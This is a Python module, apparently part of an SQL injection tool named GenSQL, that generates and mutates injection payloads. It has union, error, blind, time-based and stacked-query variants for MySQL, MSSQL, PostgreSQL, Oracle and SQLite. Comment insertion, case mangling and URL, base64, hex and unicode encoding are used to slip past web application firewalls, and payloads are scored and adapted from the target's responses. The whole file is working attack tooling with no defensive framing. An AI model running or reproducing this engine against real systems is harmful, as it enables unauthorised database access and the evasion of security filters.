#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
GenSQL AI Payload Engine - Offline AI-driven payload mutation
Author: Jeevraj
Features:
  - Pattern-based payload generation
  - Adaptive learning from responses
  - DBMS-specific payload optimization
  - Encoding/obfuscation selection
"""

import re
import random
import hashlib
from collections import defaultdict, Counter

class AIPayloadEngine(object):
    """
    Offline AI payload mutation engine.
    Uses pattern matching and scoring to generate optimal payloads.
    """

    def __init__(self, offline=True, dbms=None, verbose=False):
        self.offline = offline
        self.dbms = dbms or "mysql"
        self.verbose = verbose
        self.learned_patterns = defaultdict(float)
        self.response_cache = {}
        self.payload_scores = {}
        self.mutation_count = 0

    def generate_payload(self, base_payload, technique="union", encoding="none"):
        """
        Generate optimized payload with mutations.
        
        Args:
            base_payload: Base SQL payload
            technique: Injection technique (union, error, blind, time, stacked)
            encoding: Encoding method (none, url, base64, hex, double)
        
        Returns:
            Mutated payload string
        """
        payload = base_payload
        
        # Apply technique-specific mutations
        if technique == "union":
            payload = self._mutate_union(payload)
        elif technique == "error":
            payload = self._mutate_error(payload)
        elif technique == "blind":
            payload = self._mutate_blind(payload)
        elif technique == "time":
            payload = self._mutate_time(payload)
        elif technique == "stacked":
            payload = self._mutate_stacked(payload)
        
        # Apply encoding
        payload = self._apply_encoding(payload, encoding)
        
        # Learn from payload patterns
        self._learn_pattern(base_payload, payload)
        self.mutation_count += 1
        
        return payload

    def _mutate_union(self, payload):
        """Mutate UNION-based payload — always produces a transformation."""
        mutations = [
            # Comment injection between SQL keywords (case-insensitive regex)
            lambda p: re.sub(r'(?i)\b(UNION)\b', r'/**/\1/**/', p),
            lambda p: re.sub(r'(?i)\b(SELECT)\b', r'/**/\1/**/', p),
            # Case mangling on keywords
            lambda p: re.sub(r'(?i)\b(union|select|from|where|and|or)\b',
                             lambda m: ''.join(c.upper() if i % 2 == 0 else c.lower()
                                               for i, c in enumerate(m.group())), p),
            # Whitespace → comment substitution
            lambda p: p.replace(' ', '/**/') if ' ' in p else p + '/**/',
            # Comma → space-padded comma (for column lists)
            lambda p: re.sub(r',(?!\s)', ', ', p),
            # Apostrophe → hex equivalent for string literals
            lambda p: p.replace("'", "0x27") if "'" in p else p.replace('--', '-- '),
            # Add inline comment to break keyword patterns
            lambda p: re.sub(r'(?i)\b(AND|OR)\b', r'/**/\1/**/', p) if re.search(r'\b(AND|OR)\b', p, re.I) else '/**/' + p,
        ]
        return random.choice(mutations)(payload)

    def _mutate_error(self, payload):
        """Mutate error-based payload — inject DBMS-specific error triggers."""
        dbms_tricks = {
            "mysql":    ["EXTRACTVALUE(1,CONCAT(0x7e,({})))","UPDATEXML(1,CONCAT(0x7e,({})),1)",
                         "EXP(~(SELECT*FROM({})x))"],
            "mssql":    ["CONVERT(int,({}))","CAST(({}) AS int)","@@version+0"],
            "postgres": ["CAST(({}) AS integer)","1/0+({})","CHR(58)||({})"],
            "oracle":   ["DBMS_UTILITY.SQLID_TO_SQLHASH({})","UTL_INADDR.GET_HOST_NAME({})"],
        }
        tricks = dbms_tricks.get(self.dbms.lower(), dbms_tricks["mysql"])
        trigger = random.choice(tricks)
        # Wrap payload in error trigger if it looks like a subquery, else just inject
        if 'SELECT' in payload.upper():
            return trigger.format(payload)
        else:
            return trigger.format('SELECT ' + payload)

    def _mutate_blind(self, payload):
        """Mutate blind-based payload — always produces a transformation."""
        # Pick a mutation that always changes something
        mutations = [
            # Case-mangling on SQL keywords (always works)
            lambda p: re.sub(r'(?i)\b(AND|OR|WHERE|FROM|SELECT)\b',
                             lambda m: ''.join(c.upper() if i%2==0 else c.lower()
                                               for i, c in enumerate(m.group())), p),
            # Comment injection between AND/OR
            lambda p: re.sub(r'(?i)\b(AND|OR)\b', r'/**/\1/**/', p)
                      if re.search(r'\b(AND|OR)\b', p, re.I) else p + '-- -',
            # Replace any > with NOT BETWEEN 0 AND
            lambda p: re.sub(r'(?i)\bOR\b', '||', p)
                      if re.search(r'\bOR\b', p, re.I) else p.replace(' ', '/**/'),
            # Append comment to break trailing signatures
            lambda p: p.rstrip('- ') + '-- -',
        ]
        result = random.choice(mutations)(payload)
        # Guarantee change — fallback to whitespace mutation
        if result == payload:
            result = payload.replace(' ', '/**/')
        return result

    def _mutate_time(self, payload):
        """Mutate time-based payload — substitute sleep function with DBMS-equivalent."""
        # Replace SLEEP with DBMS-specific equivalent (always transforms)
        dbms_alternatives = {
            "mysql":    ["SLEEP({})", "BENCHMARK({c}*100000,MD5(1))", "GET_LOCK('x',{})"],
            "mssql":    ["WAITFOR DELAY '0:0:{}'", "WAITFOR TIME '23:59:{}'"],
            "postgres": ["pg_sleep({})", "pg_sleep_for('{} seconds')"],
            "oracle":   ["DBMS_LOCK.SLEEP({})", "DBMS_SESSION.SLEEP({})"],
            "sqlite":   ["RANDOMBLOB({}*1000000)", "LIKE('truelies',UPPER(HEX(RANDOMBLOB({}*1000))))"],
        }
        import random as _rnd
        sleep_alts = dbms_alternatives.get(self.dbms.lower(), dbms_alternatives["mysql"])
        delay = _rnd.randint(2, 7)
        # Replace any existing SLEEP/WAITFOR with a random alternative
        result = re.sub(r'(?i)\bSLEEP\s*\(\s*\d+\s*\)',
                        _rnd.choice(sleep_alts).format(delay, c=delay * 1000), payload)
        if result == payload:
            # No existing sleep call — inject at end
            inject = _rnd.choice(sleep_alts).format(delay, c=delay * 1000)
            result = payload.rstrip('- ') + '; SELECT ' + inject + '-- -'
        return result

    def _mutate_stacked(self, payload):
        """Mutate stacked query payload — inject comment-separated secondary statement."""
        import random as _rnd
        secondary_stmts = [
            "SELECT 1",
            "SELECT VERSION()",
            "SELECT DATABASE()",
            "SELECT USER()",
            "SELECT SLEEP(0)",
        ]
        stmt = _rnd.choice(secondary_stmts)
        if ';' in payload:
            # Payload already has stacked statement — add another
            return payload.rstrip('- ') + '; ' + stmt + '-- -'
        elif re.search(r'(?i)\bSELECT\b', payload):
            # Inject via comment chain on SELECT keyword
            return re.sub(r'(?i)\b(SELECT)\b', r'/**/\1/**/', payload, count=1)
        else:
            # No SELECT and no semicolon — append a stacked statement
            return payload.rstrip('- ') + '; ' + stmt + '-- -'

    def _apply_encoding(self, payload, encoding):
        """Apply encoding transformations to payload"""
        if encoding == "none":
            return payload
        elif encoding == "url":
            import urllib.parse
            return urllib.parse.quote(payload)
        elif encoding == "base64":
            import base64
            return base64.b64encode(payload.encode()).decode()
        elif encoding == "hex":
            return "0x" + payload.encode().hex()
        elif encoding == "double":
            import urllib.parse
            return urllib.parse.quote(urllib.parse.quote(payload))
        elif encoding == "unicode":
            return "".join(f"%u{ord(c):04x}" for c in payload)
        return payload

    def _learn_pattern(self, base, mutated):
        """Learn successful patterns from mutations — store actual payload strings."""
        if mutated not in self.learned_patterns:
            self.learned_patterns[mutated] = 0.0
        self.learned_patterns[mutated] += 1.0

    def score_payload(self, payload, response_indicators=None):
        """
        Score payload effectiveness based on patterns.
        
        Args:
            payload: Payload to score
            response_indicators: List of success indicators in response
        
        Returns:
            Score 0-1.0
        """
        score = 0.5  # baseline
        
        # Reward shorter payloads (evasion)
        if len(payload) < 50:
            score += 0.1
        
        # Reward payloads without common WAF triggers
        waf_triggers = ["union", "select", "drop", "insert", "delete"]
        trigger_count = sum(1 for t in waf_triggers if t.lower() in payload.lower())
        score -= trigger_count * 0.05
        
        # Reward known successful patterns (by payload string, not hash)
        if payload in self.learned_patterns:
            score += self.learned_patterns[payload] * 0.01
        
        # Boost score based on cached response analysis
        cached = self.response_cache.get(payload)
        if cached == "error_based":
            score += 0.20
        elif cached == "time_based":
            score += 0.15
        elif cached == "verbose":
            score += 0.10
        
        return min(1.0, max(0.0, score))

    def get_best_payloads(self, count=5):
        """
        Get top-scoring payloads.
        
        Returns:
            List of (payload_string, score) tuples
        """
        sorted_patterns = sorted(
            self.learned_patterns.items(),
            key=lambda x: x[1],
            reverse=True
        )
        return sorted_patterns[:count]

    def adapt_to_response(self, payload, response_text):
        """
        Analyze response and adapt future payloads.
        
        Args:
            payload: Sent payload
            response_text: Response body
        """
        # Response analysis — result is used by score_payload
        if "error" in response_text.lower():
            self.response_cache[payload] = "error_based"
            self.learned_patterns[payload] = self.learned_patterns.get(payload, 0.0) + 0.5
        elif "timeout" in response_text.lower():
            self.response_cache[payload] = "time_based"
            self.learned_patterns[payload] = self.learned_patterns.get(payload, 0.0) + 0.3
        elif len(response_text) > 100:
            self.response_cache[payload] = "verbose"
            self.learned_patterns[payload] = self.learned_patterns.get(payload, 0.0) + 0.1

    def reset(self):
        """Reset learned patterns"""
        self.learned_patterns.clear()
        self.response_cache.clear()
        self.payload_scores.clear()
        self.mutation_count = 0

